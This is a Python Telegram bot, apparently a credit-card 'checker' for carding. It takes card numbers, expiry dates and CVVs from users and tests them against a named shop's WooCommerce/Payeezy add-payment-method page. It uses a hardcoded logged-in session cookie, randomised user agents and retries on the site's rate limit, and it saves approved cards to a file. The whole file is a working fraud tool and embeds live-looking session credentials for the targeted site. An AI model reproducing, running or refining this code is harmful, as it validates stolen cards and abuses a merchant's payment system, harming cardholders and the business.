#!/usr/bin/env python3
"""
Payeezy Auth Telegram Bot
Converted from PHP to Python with Telegram Bot Interface
Original Credits: @Eleosvanberg
"""

import re
import json
import time
import random
import os
import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from telegram.constants import ParseMode
import logging

# Enable logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Configuration
GATE = 'Payeezy Auth'
CREDITS = "@Eleosvanberg"
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"  # Replace with your bot token

# Cookie string - CHANGE THESE COOKIES WITH FRESH ONES WHEN EXPIRED
COOKIE_STRING = 'sbjs_migrations=1418474375998%3D1; sbjs_current_add=fd%3D2025-11-19%2005%3A04%3A17%7C%7C%7Cep%3Dhttps%3A%2F%2Fshop.bigcedar.com%2Fmy-account%2Fadd-payment-method%2F%7C%7C%7Crf%3D%28none%29; sbjs_first_add=fd%3D2025-11-19%2005%3A04%3A17%7C%7C%7Cep%3Dhttps%3A%2F%2Fshop.bigcedar.com%2Fmy-account%2Fadd-payment-method%2F%7C%7C%7Crf%3D%28none%29; sbjs_first=typ%3Dtypein%7C%7C%7Csrc%3D%28direct%29%7C%7C%7Cmdm%3D%28none%29%7C%7C%7Ccmp%3D%28none%29%7C%7C%7Ccnt%3D%28none%29%7C%7C%7Cid%3D%28none%29%7C%7C%7Ctrm%3D%28none%29%7C%7C%7Cmtke%3D%28none%29; mtk_src_trk=%7B%22type%22%3A%22typein%22%2C%22url%22%3A%22(none)%22%2C%22mtke%22%3A%22(none)%22%2C%22utm_campaign%22%3A%22(none)%22%2C%22utm_source%22%3A%22(direct)%22%2C%22utm_medium%22%3A%22(none)%22%2C%22utm_content%22%3A%22(none)%22%2C%22utm_id%22%3A%22(none)%22%2C%22utm_term%22%3A%22(none)%22%2C%22session_entry%22%3A%22https%3A%2F%2Fshop.bigcedar.com%2Fmy-account%2Fadd-payment-method%2F%22%2C%22session_start_time%22%3A%222025-11-19%2005%3A04%3A17%22%2C%22session_pages%22%3A%221%22%2C%22session_count%22%3A%221%22%7D; _ga=GA1.1.1727385897.1763530458; sbjs_udata=vst%3D1%7C%7C%7Cuip%3D%28none%29%7C%7C%7Cuag%3DMozilla%2F5.0%20%28Linux%3B%20Android%2010%3B%20K%29%20AppleWebKit%2F537.36%20%28KHTML%2C%20like%20Gecko%29%20Chrome%2F137.0.0.0%20Mobile%20Safari%2F537.36; MrSoftwareSettings=%7B%22useIframeView%22%3A%22true%22%7D; sbjs_current=%C2%9E%C3%A9e; _fbp=fb.1.1763731886224.743283333399017618.AQ; woocommerce_items_in_cart=1; wordpress_logged_in_aedf132947200afb1f1f9a4d8d526274=hebhydx%7C1764941856%7C1OgqFFB0qPuliIfxYPBz2PlRqAQ3Fnww6NoBnJI3G47%7C92470ba47c033495e0be9ac737d02e11e69ce0c9bfeaeadc886499281e684a05; tk_ai=jetpack%3Ad1RxmwFt69uSMslF2oLiGVx4; wp_woocommerce_session_aedf132947200afb1f1f9a4d8d526274=4354%7C1763904701%7C1763818301%7C%24generic%24Vy6BsrGuliwLzCIMdY0dWwJ0N6MzuQfA78Regukm; wfwaf-authcookie-0429e2baf5130ae1c2dc80fbb987e925=4354%7Cother%7Cread%7C73ea51457a43823a41102b8a6ebc7eaffe55d8e8fc00d4ba1f12047263963449; woocommerce_cart_hash=83904f967b71fc44d831e7f6f18cd334; __cf_bm=aZ6MJPZpSqn6tcMZVLIIdH134hXOpzn8l2o4orDKWBY-1763733250-1.0.1.1-NboFwn4qgz8zQPaPjV0fqbHmlwRF5B557hQo6LhkTRUQJZD3VZGk4P0wO4tSpQKRDNvN0yZxBnJx3qcnf8Buzkd2Kd8U3nGmiuweGvmU6Rk; sbjs_session=pgs%3D16%7C%7C%7Ccpg%3Dhttps%3A%2F%2Fshop.bigcedar.com%2Fmy-account%2Fadd-payment-method%2F; _ga_VPV0GETWKQ=GS2.1.s1763731095$o4$g1$t1763733269$j41$l0$h0; tk_qs='

# Retry configuration
MAX_RETRIES = 3
WAIT_TIME = 20  # seconds

# Admin user IDs (add your Telegram user ID here)
ADMIN_IDS = []  # Example: [123456789, 987654321]


def get_str(string, start, end):
    """Extract substring between start and end markers"""
    try:
        str_split = string.split(start)
        if len(str_split) > 1:
            return str_split[1].split(end)[0]
    except:
        pass
    return ""


def gen_random_user_agent():
    """Generate a random User-Agent string"""
    platforms = ['Windows NT', 'Macintosh', 'Linux', 'Android', 'iOS']
    browsers = ['Mozilla', 'Chrome', 'Opera', 'Safari', 'Edge', 'Firefox']
    
    platform = random.choice(platforms)
    version = f"{random.randint(11, 99)}.{random.randint(11, 99)}"
    browser = random.choice(browsers)
    chrome_version = f"{random.randint(11, 99)}.0.{random.randint(1111, 9999)}.{random.randint(111, 999)}"
    
    return f"{browser}/5.0 ({platform} {random.randint(11, 99)}.0; Win64; x64) AppleWebKit/{version} (KHTML, like Gecko) {browser}/{version}.{chrome_version} Safari/{version}.{random.randint(11, 99)}"


def parse_card_info(lista):
    """Parse card information from input string"""
    # Extract all digit sequences
    matches = re.findall(r'(\d+)', lista)
    
    if len(matches) >= 4:
        cc = matches[0]
        mes = matches[1]
        ano = matches[2]
        cvv = matches[3]
        return cc, mes, ano, cvv
    
    return None, None, None, None


def format_card_display(cc, mes, ano, cvv):
    """Format card for display (mask middle digits)"""
    if len(cc) >= 12:
        masked = cc[:6] + "X" * (len(cc) - 10) + cc[-4:]
    else:
        masked = cc
    return f"{masked}|{mes}|{ano}|{cvv}"


def check_card(lista):
    """Main function to check card validity"""
    # Parse card info
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Invalid card format",
            "Took": "0.0",
            "Retries": 0
        }
    
    retry_count = 0
    
    while True:
        start_time = time.time()
        
        # Create session
        session = requests.Session()
        session.verify = False  # Disable SSL verification
        
        # --- 1st Request: Get Nonce ---
        headers1 = {
            'authority': 'shop.bigcedar.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'max-age=0',
            'referer': 'https://shop.bigcedar.com/my-account/add-payment-method/',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'User-Agent': gen_random_user_agent(),
            'Cookie': COOKIE_STRING,
        }
        
        try:
            response1 = session.get(
                'https://shop.bigcedar.com/my-account/add-payment-method/',
                headers=headers1,
                timeout=30
            )
            time1 = time.time() - start_time
            result1 = response1.text
        except Exception as e:
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": f"Request Error: {str(e)}",
                "Took": "0.0",
                "Retries": retry_count
            }
        
        # Extract nonce
        nonce = get_str(result1, 'name="woocommerce-add-payment-method-nonce" value="', '"')
        
        if not nonce:
            # Try alternative nonce extraction
            nonce = get_str(result1, '"woocommerce-add-payment-method-nonce" value="', '"')
        
        if not nonce:
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": "Session Expired - Change Cookies",
                "Took": f"{time1:.1f}",
                "Retries": retry_count
            }
        
        # --- 2nd Request: Add Payment Method ---
        headers2 = {
            'authority': 'shop.bigcedar.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'cache-control': 'max-age=0',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://shop.bigcedar.com',
            'referer': 'https://shop.bigcedar.com/my-account/add-payment-method/',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'User-Agent': gen_random_user_agent(),
            'Cookie': COOKIE_STRING,
        }
        
        post_data = {
            'payment_method': 'first_data_payeezy_gateway_credit_card',
            'wc-first-data-payeezy-gateway-credit-card-context': 'shortcode',
            'wc-first-data-payeezy-gateway-credit-card-account-number': cc,
            'wc-first-data-payeezy-gateway-credit-card-expiry': f'{mes} / {ano}',
            'wc-first-data-payeezy-gateway-credit-card-csc': cvv,
            'wc-first-data-payeezy-gateway-credit-card-tokenize-payment-method': 'true',
            'woocommerce-add-payment-method-nonce': nonce,
            '_wp_http_referer': '/my-account/add-payment-method/',
            'woocommerce_add_payment_method': '1'
        }
        
        start_time2 = time.time()
        try:
            response2 = session.post(
                'https://shop.bigcedar.com/my-account/add-payment-method/',
                headers=headers2,
                data=post_data,
                timeout=30
            )
            time2 = time.time() - start_time2
            result = response2.text
        except Exception as e:
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": f"Request Error: {str(e)}",
                "Took": f"{time1:.1f}",
                "Retries": retry_count
            }
        
        total_time = time1 + time2
        
        # --- Response Analysis ---
        
        # Approved
        if "Nice! New payment method added" in result:
            # Save to file
            with open('Payeezy_Auth.txt', 'a') as f:
                f.write(lista + '\n')
            
            return {
                "Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅",
                "Response": "Approved",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }
        
        # Wait 20 seconds response - WITH RETRY
        elif "You cannot add a new payment method so soon after the previous one. Please wait for 20 seconds." in result or "Please wait 20" in result:
            if retry_count < MAX_RETRIES:
                retry_count += 1
                time.sleep(WAIT_TIME)
                continue  # Retry
            else:
                return {
                    "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                    "Response": "Please Wait For 20 Seconds - Max Retries Reached",
                    "Took": f"{total_time:.1f}",
                    "Retries": retry_count
                }
        
        # Declined - Extract error message
        else:
            error_pattern = r'<ul class="woocommerce-error" role="alert">\s*<li>\s*(.*?)\s*</li>'
            match = re.search(error_pattern, result, re.DOTALL)
            
            if match:
                alert_text = match.group(1).strip()
                # Try to extract status code message
                code_match = re.search(r'Status code \d+: (.*)', alert_text)
                if code_match:
                    alert_text = code_match.group(1).strip()
                message = alert_text
            else:
                message = "Error"
            
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": message,
                "Took": f"{total_time:.1f}",
                "Retries": retry_count
            }


# ========== TELEGRAM BOT HANDLERS ==========

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user = update.effective_user
    welcome_message = f"""
🎉 <b>Welcome to {GATE} Bot!</b>

👋 Hello {user.first_name}!

<b>How to use:</b>
Send card details in this format:
<code>CC|MM|YY|CVV</code>

<b>Example:</b>
<code>4532123456789012|12|25|123</code>

<b>Commands:</b>
/start - Show this message
/help - Get help
/info - Bot information

<b>Credits:</b> {CREDITS}
"""
    
    keyboard = [
        [InlineKeyboardButton("📖 Help", callback_data='help'),
         InlineKeyboardButton("ℹ️ Info", callback_data='info')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        welcome_message,
        parse_mode=ParseMode.HTML,
        reply_markup=reply_markup
    )


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    help_text = """
📖 <b>Help - How to Use</b>

<b>Card Format:</b>
Send your card in this format:
<code>CC|MM|YY|CVV</code>

Where:
• CC = Card Number (16 digits)
• MM = Expiry Month (2 digits)
• YY = Expiry Year (2 digits)
• CVV = CVV Code (3-4 digits)

<b>Example:</b>
<code>4532123456789012|12|25|123</code>

<b>Response:</b>
✅ Approved - Card is valid
❌ Declined - Card is invalid

<b>Note:</b>
The bot will automatically retry if rate limited.
"""
    
    await update.message.reply_text(help_text, parse_mode=ParseMode.HTML)


async def info_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /info command"""
    info_text = f"""
ℹ️ <b>Bot Information</b>

<b>Gate:</b> {GATE}
<b>Credits:</b> {CREDITS}
<b>Version:</b> 2.0 (Python)

<b>Features:</b>
• Automatic retry on rate limit
• Secure card checking
• Fast response time
• User-friendly interface

<b>Status:</b> 🟢 Online
"""
    
    await update.message.reply_text(info_text, parse_mode=ParseMode.HTML)


async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle button callbacks"""
    query = update.callback_query
    await query.answer()
    
    if query.data == 'help':
        help_text = """
📖 <b>Help - How to Use</b>

<b>Card Format:</b>
<code>CC|MM|YY|CVV</code>

<b>Example:</b>
<code>4532123456789012|12|25|123</code>

Send your card details and get instant results!
"""
        await query.edit_message_text(help_text, parse_mode=ParseMode.HTML)
    
    elif query.data == 'info':
        info_text = f"""
ℹ️ <b>Bot Information</b>

<b>Gate:</b> {GATE}
<b>Credits:</b> {CREDITS}
<b>Status:</b> 🟢 Online

Fast and reliable card checking!
"""
        await query.edit_message_text(info_text, parse_mode=ParseMode.HTML)


async def check_card_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle card checking messages"""
    user = update.effective_user
    lista = update.message.text.strip()
    
    # Parse card info for display
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        await update.message.reply_text(
            "❌ <b>Invalid Format!</b>\n\n"
            "Please use: <code>CC|MM|YY|CVV</code>\n"
            "Example: <code>4532123456789012|12|25|123</code>",
            parse_mode=ParseMode.HTML
        )
        return
    
    # Send processing message
    processing_msg = await update.message.reply_text(
        "⏳ <b>Processing...</b>\n"
        f"Card: <code>{format_card_display(cc, mes, ano, cvv)}</code>",
        parse_mode=ParseMode.HTML
    )
    
    # Check the card
    result = check_card(lista)
    
    # Format response
    status_emoji = "✅" if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result['Status'] else "❌"
    
    response_text = f"""
{status_emoji} <b>{result['Status']}</b>

<b>Card:</b> <code>{format_card_display(cc, mes, ano, cvv)}</code>
<b>Response:</b> {result['Response']}
<b>Time:</b> {result['Took']}s
<b>Retries:</b> {result.get('Retries', 0)}

<b>Checked by:</b> {user.first_name}
<b>Gate:</b> {GATE}
<b>Credits:</b> {CREDITS}
"""
    
    # Update the processing message with result
    await processing_msg.edit_text(response_text, parse_mode=ParseMode.HTML)
    
    # Log the check
    logger.info(f"User {user.id} ({user.username}) checked card: {format_card_display(cc, mes, ano, cvv)} - {result['Status']}")


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")
    
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "❌ <b>An error occurred!</b>\n\n"
            "Please try again later or contact support.",
            parse_mode=ParseMode.HTML
        )


def main():
    """Start the bot"""
    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    # Check if bot token is set
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("❌ ERROR: Please set your BOT_TOKEN in the script!")
        print("Get your token from @BotFather on Telegram")
        return
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("info", info_command))
    application.add_handler(CallbackQueryHandler(button_callback))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, check_card_message))
    
    # Add error handler
    application.add_error_handler(error_handler)
    
    # Start the bot
    print(f"🤖 {GATE} Bot is starting...")
    print(f"Credits: {CREDITS}")
    print("Bot is running! Press Ctrl+C to stop.")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
